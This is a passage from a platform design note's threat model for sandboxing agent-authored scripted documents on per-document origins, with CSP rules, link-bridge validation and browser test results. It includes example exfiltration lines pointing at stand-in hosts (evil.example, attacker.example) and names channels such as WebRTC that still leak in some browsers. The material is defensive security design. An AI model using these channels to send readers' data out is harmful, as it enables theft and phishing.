  `script_profile`, omit-inheritance on update/edit, version-N profile on
  `restoreVersionCore`, and `publishDocumentCore` enforcing the Round 9
  born-private invariant for `author.kind === "agent"` + `script_profile ===
  "scripted"` whatever `DEFAULT_DOCUMENT_VISIBILITY` says), **`src/contract.ts`
  adding `scripted_version_requires_promote`** (`409` error code;
  **`OPENAPI_INFO_VERSION` `3.1.0` → `3.2.0`**), **promotion & visibility-flip
  transparency** (`src/manage.ts` per-row profile column/badge, amber
  `.notice.warn` + `"Publish scripted"` labeling, private→public safeguard
  refusing silent `coalesce` on unstaged scripted `current_ver` in
  `src/document-lifecycle.ts` while static docs keep one-click `coalesce`, plus
  amber warning on visibility flip for staged scripted targets; `src/console.ts`
  document list & review queue showing `script_profile` with
  `?script_profile=static|scripted` filter), and `Cross-Origin-Opener-Policy:
  same-origin` on app-origin HTML pages.
- **Mobile app (Flutter — external repo, hard pre-PR-4b gate):** audit HTML
  renderer for `/d/*` and `/s/*` App Links / Universal Links and
  `X-Script-Profile: scripted` handling before opening agent HTTP/MCP scripted
  write doors in PR 4b (§11.2).
- `src/index.ts`, `src/metadata.ts`, `src/cors.ts`,
  `src/mcp-tools/{publish,update,edit}-document.ts`, `src/mcp-tool-fields.ts`,
  `src/contract.ts`, `src/openapi.ts`, `openapi.json` (PR 4b) — **agent HTTP &
  MCP scripted write doors** (`X-Doc-Script-Profile` request header on `POST /d`
  / `PUT /d/:id`, `script_profile` input on MCP `publish_document` /
  `update_document`, omit-inheritance on `PUT /d/:id` / `update_document` /
  `edit_document`, born-private rule enforced for all agent scripted publishes,
  rejected when `ALLOW_DOCUMENT_SCRIPTS` is off; `visibility` and `promote`
  remain operator-only; **`OPENAPI_INFO_VERSION` `3.2.0` → `3.3.0`**).
- **Contract docs in lockstep per PR (PR 2, PR 3, PR 4a, PR 4b) + PR 5 wrap-up:**
  Each implementation PR updates its own contract docs in the same commit
  (`docs/http-api.md`, `skills/publishing.md`, MCP tool descriptions keeping
  `test/mcp-keep-list.test.mjs` green, `openapi.json`,
  `docs/cloudflare-setup.md` + `docs/agent-setup-runbook.md` in lockstep,
  `CLAUDE.md`/`README.md` for migration `0022`, and SOLO spec §0/§5/§7) and
  runs `npm run build:openapi && npm run build:docs`. PR 5 completes
  `docs/security-model.md`, `docs/feature-roadmap.md`, final `CLAUDE.md` /
  `README.md` polish, this note's status flip to BUILT, and `npm run build:docs`.

## 14. Threat model

- **Trust posture (Round 6): sandbox-first, agent-open scripted publishing.**
  Any authenticated agent may publish scripted versions once
  `ALLOW_DOCUMENT_SCRIPTS=true` is enabled (operator-only scripted opt-in is
  dropped, §9.1). Therefore, **untrusted/buggy agent-authored JavaScript** is
  the primary adversary inside the content frame: the sandbox, per-document
  origin isolation, CSP, viewer chrome, and `postMessage` validation — not
  write-time operator approval — are the load-bearing defenses. Visibility and
  publication promotion (`published_ver`, GitHub issue #43) remain strictly
  operator-only so an agent cannot expose a scripted draft to anonymous
  open-web readers without operator promotion.
- **Why `allow-scripts allow-same-origin` is NOT a sandbox escape here.**
  An embedded document can strip its own `<iframe sandbox>` attribute only if it
  is same-origin with its parent page (`window.frameElement` /
  `window.parent.document`). Because `<docid>.slopcafe.tech` is a different
  registrable domain from `slopcafe.com`, the Same-Origin Policy blocks parent
  access unconditionally (`document.domain` setter also throws under sandbox);
  because `<docid>` is unique to that document (and enforced via host-to-path
  binding before D1), no sibling document shares the origin; and because
  `slopcafe.tech` holds no app cookies, there are no app credentials to steal.
  Single-domain mode refuses `ALLOW_DOCUMENT_SCRIPTS` outright (§5).
- **Viewer `postMessage` bridge containment (§9.2–§9.3).**
  The shell (`/shell.js` in `src/serve-shell.ts`) registers **only** a single,
  strictly validated `message` listener on live scripted shells carrying
  `data-doc-origin` (zero `message` listeners registered on static shells or
  opaque `/d/:id/v/:n` draft previews). It enforces:
  1. exact `event.source === iframe.contentWindow` (rejecting script-created
     `about:blank` child frames) and exact `event.origin ===
     https://<docid>.slopcafe.tech` (never `"null"`, never `"*"`, never
     prefix/suffix matching — rejecting frames that failed a navigation);
  2. strict schema & length bounds (`ns: "slopcafe.viewer"`, `v: 1`,
     `doc:ready`, `doc:open-link`, `doc:set-fragment`; 512-char external URL
     cap);
  3. **canonical `https:`-only URLs (`parsed.href`, never raw `d.url`)** with
     no embedded credentials, rejecting trailing-dot hosts (`slopcafe.tech.`
     normalized before suffix check), IP literals, `localhost`, and
     single-label hosts in prod, an anchored-regex `APP_ORIGIN` safe-path
     allowlist rejecting any `"%"` in `parsed.pathname` (blocking `/logout`,
     `/login`, `/authorize`, `/admin/*`, `/d/*/manage`, `/d/*/raw`, `/mcp`),
     and rejection of raw `*.slopcafe.tech` URLs;
  4. **recent user activation pre-filter** (`navigator.userActivation.isActive`,
     dropped everywhere without UA sniffing if the PR 4a Safari staging test
     fails) + cooldown and sliding-window rate limits + single in-flight bar
     concurrency;
  5. **every tab open performed via a real user click on `<a
     href="${parsed.href}" target="_blank" rel="noopener noreferrer">`** inside
     a **fixed, non-shifting viewer chrome bar** (never `window.open()`, which
     always returns `null` under `noopener`, and never giving the scripted
     frame a `WindowProxy` handle) — with **mandatory `"Leaving Slopcafe for
     <parsed.host>"` confirmation** for every external host (showing full
     `parsed.host` with port, full `parsed.pathname`, explicit query-length
     disclosure, and explicit URL fragment disclosure; direct-open mode
     deleted, decided in Round 8, tightened Round 9), click-jacking defenses
     (zero iframe layout shift, ~700 ms Open arming delay, initial focus on
     Cancel, ignoring Enter/Space until armed, ~30 s auto-dismiss freeing the
     in-flight slot), and `textContent`-only DOM construction (zero `innerHTML`,
     zero `eval`, zero top-level navigation sinks);
  6. hash-only `history.replaceState` updates for the optional fragment bridge
     (strict `/^#[A-Za-z0-9._-]{1,127}$/` grammar — blocking `#:~:text=…` and
     `#/admin/console` — never altering origin, path, or query, and never
     trapping Back-button history).
  The server-prepended scripted runtime prelude (always preceded by
  `<!doctype html>\n` so `document.compatMode === "CSS1Compat"`) is explicitly
  **ergonomics only, never a security boundary** — all enforcement lives in
  `slopcafe.com`.
- **Cross-document origin binding (`timingSafeEqual(hostLabel, docOriginLabel(pathId, ORIGIN_LABEL_KEY))`).**
  Every content `/raw` request validates that the 26-char HMAC host label
  matches `:id` in the path (and `token.d` on private/historical reads) **before
  touching D1**. Document A's origin can never serve Document B's bytes,
  preventing origin-confusion attacks on `localStorage`/`IndexedDB`.
- **Explicit worker & Service Worker denial.** `RAW_CSP` emits explicit
  `worker-src 'none'; child-src 'none'; frame-src 'none'; object-src 'none';
  manifest-src 'none'` rather than relying on `default-src 'none'` (since
  `worker-src` falls back to `script-src`, not `default-src`, once `script-src`
  is set). Scripted `script-src` never includes `'self'`, content hosts never
  emit a JavaScript MIME type, and `contentHandler` returns opaque `404` for
  any request carrying a `Service-Worker` header — preventing a Service Worker
  from persisting past revoke and intercepting future `?t=` tokens (§8).
- **Self-navigation containment (closed via framed-only + exact `frame-src`).**
  `sandbox` never stops a context from navigating *itself* (`location =
  "https://evil.example/?d=…"`), and CSP `navigate-to` was removed from W3C
  CSP3 with zero browser support. Under the Round 5 framed-only decision,
  `<docid>.slopcafe.tech` serves bytes **only** as an iframe (`Sec-Fetch-Dest:
  iframe`) framed by `slopcafe.com` (`frame-ancestors https://slopcafe.com`),
  redirecting top-level browser visits (`Sec-Fetch-Dest: document`) to
  `slopcafe.com` and failing closed (`404`) on anything else. Consequently,
  **every** rendered document — public and private, static and scripted — is
  governed by `SHELL_CSP`'s exact `frame-src https://<docid>.slopcafe.tech`,
  which blocks off-origin self-navigation exfiltration and phishing across the
  board. Defense-in-depth HTTP CSP `sandbox` remains on `/raw` responses to
  protect against shell/header drift and non-standard clients (§8).
- **Cookie bombing / cookie-jar nuisance (`Domain=slopcafe.tech`) — accepted
  non-PSL residual from any scripted document (decided in Round 5, updated
  Rounds 6 & 8).** Any agent-published scripted doc with `allow-same-origin`
  running in a browser that permits unpartitioned cross-site cookies (e.g.,
  default Chrome profiles) can write >128 KB of `Domain=slopcafe.tech` cookies,
  exceeding Cloudflare's edge request header limit (enforced *before* Transform
  Rules and Workers run) and disrupting `*.slopcafe.tech` loads in that browser
  — including static docs moved onto `*.slopcafe.tech` at rung 2 (decided in
  Round 9) — until the user manually clears `slopcafe.tech` cookies (`slopcafe.com` login, admin console,
  and API are completely unaffected). PSL is not a realistic fix for SOLO
  (≥2-year registration + PSL declines small projects not serving thousands of
  users), and operator-only scripted opt-in was dropped in Round 6 with nothing
  replacing it at Cloudflare's edge — noting that under **Option A (decided in
  Round 8)**, `allow-same-origin` applies to every live scripted version
  (including unpromoted private `current_ver` and promoted public
  `published_ver`), so unpromoted agent scripts get storage and the link bridge
  immediately while the **operator's own browser** executes unreviewed private
  scripts with `allow-same-origin`.
  **Decided posture:** the platform never sets or reads cookies on
  `slopcafe.tech` (never attach Cloudflare Access); cookie-jar nuisance from
  any document is **explicitly accepted**, paired with automatic opportunistic
  `Clear-Site-Data: "cookies"` on any `Cookie`-bearing request reaching
  `contentHandler` (auto-healing sub-128 KB cookies without touching
  `localStorage`/`IndexedDB`), manual `slopcafe.tech` cookie clearing as the
  guaranteed recovery fallback (linked from the shell's `"Document not
  loading?"` help entry), a staging cookie-bomb test, and the server-prepended
  `Document.prototype.cookie` / `window.cookieStore` freeze prelude strictly as
  **defense in depth** (accident prevention only — bypassable via `about:blank`
  iframes) (§11.1).
- **CPU-burning scripts — accepted residual (decided in Round 6).** The browser
  sandbox and CSP cannot cap JavaScript CPU time, infinite loops, or memory
  churn. Any agent-published scripted document can peg a CPU core or freeze its
  own frame. Bounded to the iframe's single event loop by explicit `worker-src
  'none'; child-src 'none'` (no background Web Workers or Service Workers) and
  hinted into a separate agent cluster/process via `Origin-Agent-Cluster: ?1`;
  recovery is closing the tab and revoking/updating the document.
- **Fake UI (e.g., fake login box) under the `slopcafe.com` address bar —
  accepted residual, contained by no network & no forms (decided in Round 6).**
  *As built, (1) below holds only in Chromium 152+. Elsewhere a script can send
  out what a reader types, over WebRTC or a hostname
  ([§14.1](#141-observed-in-a-real-browser-2026-12)).*
  Any agent-published scripted document can draw arbitrary UI inside the frame,
  such as a convincing fake Slopcafe login form or password prompt. Contained
  by: (1) **no network** (`connect-src 'none'`, `webrtc 'block'`, `data:`-only
  `img-src`/`font-src`, `worker-src 'none'`, `frame-src 'none'`), (2) **no
  forms** (`allow-forms` omitted from sandbox + `form-action 'none'` in CSP),
  (3) **no popups or self-navigation** (`allow-popups` omitted + exact
  `SHELL_CSP` `frame-src`), (4) the **strengthened visible "Scripted document"
  badge** naming the served version's author (escaped, document title
  subordinate; rendered strictly outside the iframe in `slopcafe.com` chrome
  across `/d/:id`, `/s/:slug`, `/` if homepage is scripted, `/d/:id/v/:n`, and
  retired-slug redirect interstitials), (5) `Cross-Origin-Opener-Policy:
  same-origin` on app-origin HTML, and (6) the viewer link bridge's
  user-activation pre-filter + **mandatory anti-clickjacked `"Leaving Slopcafe
  for <parsed.host>"`** confirmation bar (showing full host+port, full path,
  and explicit query length, with ~700 ms Open arming delay and 512-char
  external cap — decided in Round 8, §9.1–§9.2).
- **`public_id` exposure in DNS & TLS SNI (closed via keyed HMAC label).**
  Using the decided keyed one-way HMAC label (`docOriginLabel(public_id,
  ORIGIN_LABEL_KEY)`) checked forward against `:id` prevents `public_id` from
  being recovered from DNS resolver logs or non-ECH TLS ClientHello SNI
  (protecting unlisted public capability URLs), with the operational invariant
  that dedicated `ORIGIN_LABEL_KEY` must never rotate (§4.1).
- **Capability-URL exposure.** The `?t=` token is a bearer capability for its
  TTL (~5 min) — anyone who obtains it reads that exact doc-version on that
  document's origin until it expires. Bounded by the short TTL,
  `Referrer-Policy: no-referrer` (no referer leak), `Always Use HTTPS` +
  HSTS preload on `slopcafe.tech` via the proxied apex (protecting sibling
  subdomains on first visit, §12), and framed-only delivery (the token lives
  only in the iframe `src` attribute, never in the top-level address bar or
  browser history, and any direct top-level visit to `/raw?t=…` redirects to
  `slopcafe.com` with `?t=` stripped).
  *Operational caveat:* if Cloudflare Workers Logs (`[observability]`,
  `wrangler.toml.example`) are enabled, Cloudflare automatically logs the
  request line including query strings (`?t=…`) inside the operator's own
  Cloudflare account; never add application-level `console.log` calls that echo
  request URLs or tokens.
- **Unknown-host fail-closed & shared Worker budget.** In multi-origin mode,
  `withContentOrigin` exact-matches `APP_ORIGIN` host, strictly matches
  `<26-char-label>.slopcafe.tech`, handles bare `slopcafe.tech` apex with
  `404` or HTTPS `302` → `https://slopcafe.com`, and returns opaque `404` for
  everything else — backed by `workers_dev = false`, `preview_urls = false`,
  and the **required PR 2 Cloudflare WAF + Rate Limiting rules** on
  `slopcafe.tech` (§12).
- **Revocation still gates.** Both `/d/:id/raw` and `/d/:id/v/:n/raw` on the
  content branch check D1 existence + `revoked_at IS NULL` before serving bytes
  (§6), so a revoke kills a leaked token immediately — the token authorizes
  *visibility/history*, never *existence*.
- **Publication boundary (#43) still holds — no longer blind, and agent
  scripted publishes are always born private.** Public `/d/:id/raw` on
  `<docid>.slopcafe.tech` resolves through `SERVED_VER_SQL` (`published_ver`)
  and ignores `?t=`; `/d/:id/v/:n/raw` always requires an operator-minted
  `"version"` token even for public documents. Under the **Round 9
  birth-visibility rule**, any agent-authored scripted publish is **always born
  `private` (`published_ver = NULL`), whatever `DEFAULT_DOCUMENT_VISIBILITY`
  says**, so an agent write can never reach anonymous open-web readers without
  explicit operator promotion — and `script_profile` is surfaced explicitly
  across `DocumentListing`, `VersionListing`, Manage version history / Publish /
  visibility flip (with amber `"scripted"` warnings and refusal of silent
  `coalesce` on unstaged scripted `current_ver` via `409
  scripted_version_requires_promote`), and the operator console / review queue
  with a profile filter (§9.1).
- **No existence oracle.** Every failure on `<docid>.slopcafe.tech` (invalid
  label, host/path mismatch, `Service-Worker` header, non-iframe/non-document
  `Sec-Fetch-Dest`, missing doc, revoked doc, absent version row, no token,
  bad/expired/wrong-doc/wrong-scope token) returns the same opaque `404`.
  Top-level `Sec-Fetch-Dest: document` redirects purely syntactically before D1
  (after host-to-path binding). `If-None-Match` → `304` runs strictly *after*
  the gate.
- **No OAuth/API/CORS surface on `*.slopcafe.tech`.** Because
  `withContentOrigin` sits outside `wrapWithOAuth` and `withCors`, content
  origins expose zero OAuth endpoints, zero MCP routes, and zero CORS
  preflights at the Worker layer (Cloudflare's edge still owns `/cdn-cgi/*`,
  §12).
- **All-consumer `H` and source isolation (MCP Apps, `read_document`, `/source`,
  list/search/pack, Bearer `/raw`, mobile app).** Scripted versions never reach
  `src/mcp-app-template.html`'s shadow-root fallback (`#doc-fallback`, PR 3
  `view_document` metadata-card degradation, plus `on*=` stripped in Round 9);
  `script_profile` is emitted across every read, source, listing, search, pack,
  and version-history envelope (`read_document` for both `rendered` and
  `source`, `/d/:id/source`, `view_document`, `VersionListing`, `DocumentListing`
  `current_script_profile`/`published_script_profile`, HTTP `X-Script-Profile`
  and credentialed-only `X-Doc-Current-Script-Profile` exposed in
  `CORS_EXPOSED_RESPONSE_HEADERS`); `markdown.rs` skips `<script>` and
  explicitly handles newly admitted interactive elements (with a
  `converter_version()` bump `awh-md-v2` → `awh-md-v3` in PR 3); app-origin
  Bearer `/raw`, `/d/:id`, and `/s/:slug` add bare CSP `sandbox`; and the
  Flutter mobile app renderer is audited before PR 4b opens agent HTTP/MCP
  write doors (§11.2–§11.3).
- **What the isolation buys.** A scripted version on `<docid>.slopcafe.tech`
  runs strictly framed inside `slopcafe.com` in its own unique per-document
  origin on a distinct registrable domain (`Origin-Agent-Cluster: ?1`,
  `Cross-Origin-Resource-Policy: same-origin`, `Permissions-Policy` deny-all,
  `X-DNS-Prefetch-Control: off`), with its own private `localStorage`/`IndexedDB`,
  no app cookies, no app DOM, no sibling-document storage or DOM access, no
  Service Workers or Web Workers, no `fetch`/XHR/`WebSocket`/`EventSource`/
  `sendBeacon` under `connect-src 'none'`, no subresource loads from
  `<docid>.slopcafe.tech` (`img-src data:; font-src data:`), no in-frame
  popups/modals/forms (outbound links routed strictly through the validated
  viewer `postMessage` bridge with `noopener,noreferrer` and host disclosure),
  no self-navigation (closed by framed-only delivery + `SHELL_CSP`'s exact
  `frame-src`), no `public_id` recovery from DNS/SNI, and no sandbox break-out.
- **Residual exfiltration, DoS & phishing channels on scripted docs.**
  `connect-src 'none'` does **not** mean "zero exfiltration":
  1. *DNS prefetch & `preconnect` (`<link rel="dns-prefetch">`, `<link
     rel="preconnect">`):* CSP `default-src 'none'` does not reliably block DNS
     prefetching or dynamic DOM `<link rel="preconnect">` TCP/TLS connection
     hints across all engines; mitigated belt-and-suspenders by
     `X-DNS-Prefetch-Control: off` on content `/raw` (and sanitizer stripping of
     static `<link>`), still listed as a residual channel. **Observed in
     Chromium: the header stops neither.** `Connection-Allowlist` does (§14.1);
     Firefox and Safari are untested.
  2. *WebRTC (STUN/DNS):* `connect-src 'none'` does not govern WebRTC;
     no browser implements `webrtc 'block'`. **Observed in Chromium: datagrams
     left the frame.** `Connection-Allowlist` closes it there (§14.1); elsewhere
     it is an open two-way channel.
  3. *In-frame popups / `window.open`:* closed by omitting `allow-popups` and
     `allow-popups-to-escape-sandbox` on scripted frames (`sandbox="allow-scripts
     allow-same-origin"` only). Links open solely through the viewer
     `postMessage` bridge (`noopener,noreferrer`, no `WindowProxy` returned to
     the frame, §9.2).
  4. *User-clicked, viewer-bridged, or copied script-built links:* a script can
     dynamically build `https://attacker.example/?d=…` and either request it via
     `doc:open-link` on any page interaction or place it in `<a href="…">` for
     middle-click / copy. Mitigated for viewer-bridged clicks by exact
     source/origin validation, canonical `https:`-only enforcement, 512-char
     external URL cap, user-activation pre-filter, rate limiting, and the
     **mandatory, anti-clickjacked `"Leaving Slopcafe for <parsed.host>"`**
     confirmation bar (fixed non-shifting slot, ~700 ms Open arming delay,
     initial focus on Cancel, ~30 s auto-dismiss, full host+port, full path,
     explicit query-length disclosure, and explicit URL fragment disclosure
     before any request leaves the browser — decided in Round 8, tightened
     Round 9, §9.2); if the user still deliberately clicks
     the armed Open anchor or copies and opens the URL, the query payload
     leaves the frame.
  5. *Self-token visibility (`location.href`):* a script running in
     `/d/:id/raw?t=<token>` can read its own `?t=` query parameter from
     `location.href`. That grants nothing beyond the doc-version it is already
     executing inside (for its ~5 min TTL), and requires one of the channels
     above to leave the frame.
  6. *Fake UI / UI spoofing under the app address bar (accepted residual,
     Round 6):* a scripted doc renders inside the `slopcafe.com` shell and could
     draw a fake login box; contained by no network, no forms, no popups or
     self-navigation, the **strengthened visible "Scripted document" badge**
     above the frame, `Cross-Origin-Opener-Policy: same-origin` on app-origin
     HTML, and the link bridge's host-disclosure notice (§9.1–§9.2).
  7. *CPU-burning scripts (accepted residual, Round 6):* the sandbox cannot cap
     JS CPU or infinite loops; bounded to the iframe's single event loop by
     `worker-src 'none'` and hinted separate via `Origin-Agent-Cluster: ?1`
     (§9.1).
  8. *Domain-wide cookie bombing & cross-doc `Domain=slopcafe.tech` cookie
     channel from any scripted document (accepted non-PSL residual, Round 5 &
     Round 6):* documented in §11.1; mitigated with automatic opportunistic
     `Clear-Site-Data: "cookies"` self-healing below 128 KB, manual
     `slopcafe.tech` cookie clearing above 128 KB (`slopcafe.com` unaffected), a
     staging bomb test, and the defense-in-depth cookie/cookieStore freeze
     prelude.
- **What it does not buy.** Browser 0-days in the sandbox/CSP implementation
  remain out of scope (same non-guarantee as [`../security-model.md`](/docs/security-model)).
  Per-document origins on a separate registrable domain are defense-in-depth on
  top of the sandbox, not a replacement.

### 14.1 Observed in a real browser (2026-12)

`npm run test:browser` (`scripts/run-browser-checks.sh`, `test/browser/`) runs
the viewer in Chromium 159 against a local Worker in all three modes, on
`https://slopcafe.example` and `https://<label>.slopcafe-docs.example`, so
cookies are `Secure` and documents are same-site with each other but not with
the app. Every other hostname goes to a local canary. Each escape vector is also
run uncontained, so a silent canary means the wall held, not that the vector was
broken. It needs Playwright, and prints `SKIP` without it.

**Held:** inline script runs, for the operator on a private document and an
anonymous reader on a promoted one; each document has its own origin and its own
`localStorage` and IndexedDB, which survive a reload and which **Reset saved
data** clears for that document only; `eval`, `new Function`, WebAssembly,
workers, every subresource, `fetch`, forms, popups, top navigation and
self-navigation all fail; the frame can't read the viewer, its cookies or its
storage, or change a pixel of the strip; the bridge refuses calls with no
gesture and ignores malformed, oversized, flooded and wrong-source messages; the
same stored version is inert with scripts off and in single-domain mode.

**Did not hold, now fixed:**

- *WebRTC, connection hints and refused navigations reached the network.* CSP
  covers none of them, and Chromium reports `webrtc 'block'` as unrecognized.
  `Connection-Allowlist: (response-origin)` on scripted renders closes all three
  in Chromium 152+, including from an `about:blank` child frame.
- *Reset saved data* left a private document on "Not Found" once its token had
  expired, and added two entries to the Back button.
- Open on the "Leaving Slopcafe" bar armed after a fixed 0.7 s. Now a press on the
  bar before that restarts the delay, only a trusted single click whose press began
  after it counts (a middle click included), and Open is off while the document has
  the focus (`pressGuard`, shared with the save-a-response bar).
- The document frame had no accessible name, the link bar dropped keyboard focus
  when it closed, and the toolbar credited operator documents to a deleted agent.
- An agent's unpublished version on a private document ran with the document's saved
  data. It now runs as a preview (§10.5).
- A live frame could use Picture-in-Picture, which floats above the viewer.
  `Permissions-Policy` now denies it.

**Still unverified:**

- **Firefox and Safari, entirely.** Both ignore `Connection-Allowlist`, so expect
  WebRTC and hostname leaks to be open there. `REQUIRE_USER_ACTIVATION` depends on
  a cross-origin frame's activation reaching the parent, which only Chromium has
  shown. Safari's ephemeral framed storage is likewise untested.
- Profiles that block third-party cookies, and touch or mobile browsers.
- Anything that needs the real zone: DNS, certificates, HSTS, edge rules, and
  recovery from a cookie bomb over 128 KB.

## 15. Single-domain degradation (the default)

With `CONTENT_ORIGIN` unset every branch above collapses: `withContentOrigin` is
a pass-through, `rawSrc` returns the same-origin path, both CSP framing
directives stay `'self'`, `SANDBOX` and a static version's CSP stay byte-identical
to today (a scripted version's bytes add a CSP `sandbox`, §10.5),
no token is ever minted or checked, and `ALLOW_DOCUMENT_SCRIPTS` is refused. A
deployer who never wants JS never touches wildcard DNS or any of this — that is
the §3 constraint #1 guarantee.

## 16. Relationship to issue #26 and the specs

- **Issue #26 (FE/BE split).** Complementary, not the same work. #26 makes
  **plane 4** (operator/brand UI) optional/forkable; this note relocates
  **plane 2**'s browser bytes to `<docid>.slopcafe.tech` and keeps them
  authoritative. The shared discipline is the three-plane taxonomy: never let
  "frontend" leak into the content byte path.
- **PLATFORM-v2 spec §7.1 ([`agent-knowledge-host-spec-PLATFORM-v2.md`](/docs/spec-platform)).**
  This plan **adopts** PLATFORM-v2 §7.1's per-document origin architecture
  (`<docid>.<content-domain>` on a separate registrable domain, wildcard DNS +
  wildcard TLS, never per-project). PLATFORM-v2 remains frozen as historical
  lineage — §7.1 agrees with this plan and is cross-referenced rather than
  edited. Two concrete SOLO refinements sit on top of PLATFORM-v2 §7:
  1. *DNS-label encoding:* PLATFORM-v2 uses lowercase UUIDs as `docid`; SOLO's
     existing `public_id` is case-sensitive 22-char base64url, so SOLO maps it
     to a keyed one-way 26-char lowercase RFC 4648 base32 HMAC label
     (`docOriginLabel(public_id, ORIGIN_LABEL_KEY)`, §4.1) so `public_id` never
     leaks in DNS/SNI.
  2. *Scripted sandbox (`allow-same-origin`):* PLATFORM-v2 §7.2's Phase-2 draft
     omitted `allow-same-origin` (forcing opaque origins with no `localStorage`).
     SOLO intentionally grants `sandbox="allow-scripts allow-same-origin"` on
     `<docid>.slopcafe.tech` so stateful scripted tools (e.g., calculators) can
     persist per-document `localStorage`/`IndexedDB` safely across the
     cross-site boundary (§9–§10).
- **SOLO spec §0/§5/§7 ([`agent-knowledge-host-spec-SOLO-v1.md`](/docs/spec-solo)).**
  As this feature lands (PR 4a & PR 4b in lockstep, with final audit in PR 5),
  SOLO spec §0, §5, and §7 were updated from "single separate content domain
  … no per-document origin" to as-built per-document origins
  (`<docid>.slopcafe.tech`) and agent-open born-private scripted publishing. In
  the default configuration, same-origin under sandbox+CSP is still the
  load-bearing wall.

## 17. Deferred / future follow-ups

*(All pre-implementation design decisions are resolved in Status 2026-12 above;
items below are post-v1 follow-ups only.)*

- **Trusted-libraries allowlist (QL-874).** V1 scripted documents are inline
  `<script>` only (`script-src 'unsafe-inline'`, no modules/eval/wasm, no
  external CDNs). Curated third-party library loading is tracked separately in
  QL-874.
- **Public Suffix List (PSL) listing for `slopcafe.tech` (not a realistic fix
  for SOLO).** PSL Private submissions require ≥2 years remaining registration
  and PSL guidelines decline small projects not serving thousands of users
  (§11.1); only revisit if Slopcafe ever reaches multi-tenant scale.
- **Token TTL / re-mint UX.** If long-lived open shells with stale iframes
  prove annoying when hitting the ~5 min TTL, a tiny same-origin re-mint
  endpoint (app origin, cookie-gated) could refresh the token without a full
  shell reload. Not needed for v1 of the feature.
- **Curated font library interaction (`font-support-design.md`).** If
  self-hosted `/fonts/*` ships alongside multi-origin mode, expose those static
  font routes on a dedicated static host (or on content origins) and explicitly
  allowlist that origin in `font-src`.
- **Private→public visibility flip on unstaged scripted `current_ver` (possible
  later relaxation).** Under Round 8's decision, flipping a private document to
  public when `published_ver IS NULL` and `current_ver` is `scripted` requires
  explicit promotion first (static docs keep one-click `coalesce`, §9.1). Kyle:
  *"Explicit is fine for now. We can always change it later if it becomes a
  hassle in real-world usage."* If explicit promotion proves cumbersome in
  practice, a lighter alternative is allowing one-click `coalesce` with an amber
  warning and a required explicit confirmation checkbox/flag.
- **Two-Worker split.** Only if code blast-radius isolation on
  `*.slopcafe.tech` is later judged worth the duplicated bindings + deploy
  coordination (§4).
